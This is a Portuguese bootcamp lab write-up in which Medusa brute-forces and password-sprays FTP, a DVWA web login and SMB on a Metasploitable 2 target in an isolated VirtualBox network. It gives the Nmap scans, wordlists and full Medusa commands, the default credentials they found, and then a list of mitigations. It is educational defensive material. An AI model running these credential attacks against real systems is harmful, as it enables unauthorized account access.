# desafio-brute-force-medusa
desafio brute force - Medusa
# 🛡️ Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático desenvolvido para o bootcamp de Cibersegurança da **DIO (Digital Innovation One)**, com o objetivo de simular ataques de força bruta e *password spraying* em um ambiente de laboratório isolado, analisar resultados reais versus falsos positivos e propor medidas de mitigação.

---

## 🖥️ Ambiente de Laboratório

Todos os testes foram realizados em uma rede interna e isolada no **VirtualBox** utilizando o modo **Placa Exclusiva de Hospedeiro (Host-Only Adapter)**:

* **Máquina Atacante:** Kali Linux (`192.168.56.102`)
* **Máquina Alvo (Vulnerável):** Metasploitable 2 (`192.168.56.101`)
* **Ferramentas Utilizadas:** Nmap, Medusa, FTP Client e Navegador Web (DVWA).

---

## 🔍 1. Reconhecimento e Varredura de Rede

Com o **Nmap**, foi realizada a descoberta de dispositivos ativos na rede e o mapeamento das portas abertas no Metasploitable 2:

```bash
# Descoberta de hosts ativos
nmap -sn -n 192.168.56.0/24

# Mapeamento de portas e serviços
nmap -sV -n 192.168.56.101
```

Entre os serviços expostos identificados estavam: **FTP (21/tcp)**, **SSH (22/tcp)**, **Telnet (23/tcp)**, **HTTP (80/tcp)** e **SMB (445/tcp)**.

---

## 📝 2. Criação das Wordlists

Foram geradas listas personalizadas no terminal do Kali Linux para os diferentes cenários de ataque:

```bash
# Wordlists para FTP e HTTP (DVWA)
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

# Wordlists para Password Spraying no SMB
echo -e "user\nmsfadmin\nservice" > sbm_user.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

---

## ⚔️ 3. Simulação de Ataques com Medusa

### Cenário A: Força Bruta no Serviço FTP (Porta 21)
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp
```
* **Resultado:** Credencial válida encontrada (`User: msfadmin` | `Password: msfadmin` — `ACCOUNT FOUND`).
* **Validação:** Acesso confirmado via terminal com `ftp 192.168.56.101` (`230 Login successful`).

### Cenário B: Formulário Web (DVWA - HTTP POST)
Após inspecionar os parâmetros da requisição de login no DevTools do navegador (`Network` / `Payload`), foi executado o ataque contra o `/dvwa/login.php`:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m PAGE:/dvwa/login.php -m FORM:"username=^USER^&password=^PASS^&Login=Login" -m FAIL:"Login failed" -t 4
```
* **Análise e Validação:** O Medusa apontou múltiplos resultados como `[SUCCESS]` (falsos positivos) devido ao redirecionamento HTTP (`302`) e à presença de *CSRF token* na página do DVWA. A validação manual confirmou que a credencial administrativa válida da aplicação é `admin` / `password`.

### Cenário C: Password Spraying no Serviço SMB (Porta 445)
Simulando um cenário corporativo com controle de concorrência (`-t 2 -T 5`) contra o serviço Samba/SMB:

```bash
medusa -h 192.168.56.101 -U sbm_user.txt -P senhas_spray.txt -M smbnt -t 2 -T 5
```
* **Resultado:** Credencial encontrada com precisão sem falsos positivos: `User: msfadmin` | `Password: msfadmin` (`[SUCCESS (ADMIN$ - Access Allowed)]`).

---

## 🛡️ 4. Medidas de Mitigação e Defesa

Para proteger ambientes reais contra esses ataques, recomenda-se:

1. **Autenticação Multifator (MFA / 2FA):** Exigir um segundo fator de verificação além da senha.
2. **Bloqueio de Tentativas (Fail2ban / Rate Limiting):** Bloquear temporariamente IPs ou contas após tentativas consecutivas de login inválido.
3. **Política de Senhas Fortes:** Evitar senhas padrão ou previsíveis presentes em *wordlists* conhecidas.
4. **Protocolos Criptografados:** Substituir serviços legados como FTP e Telnet por **SFTP** e **SSH** com chaves criptográficas.
5. **Proteção Web:** Validar tokens anti-CSRF corretamente e aplicar CAPTCHA em formulários expostos.

---

## ⚠️ Aviso Legal

Todos os procedimentos documentados neste projeto foram realizados exclusivamente em ambiente de laboratório local e isolado para fins educacionais.
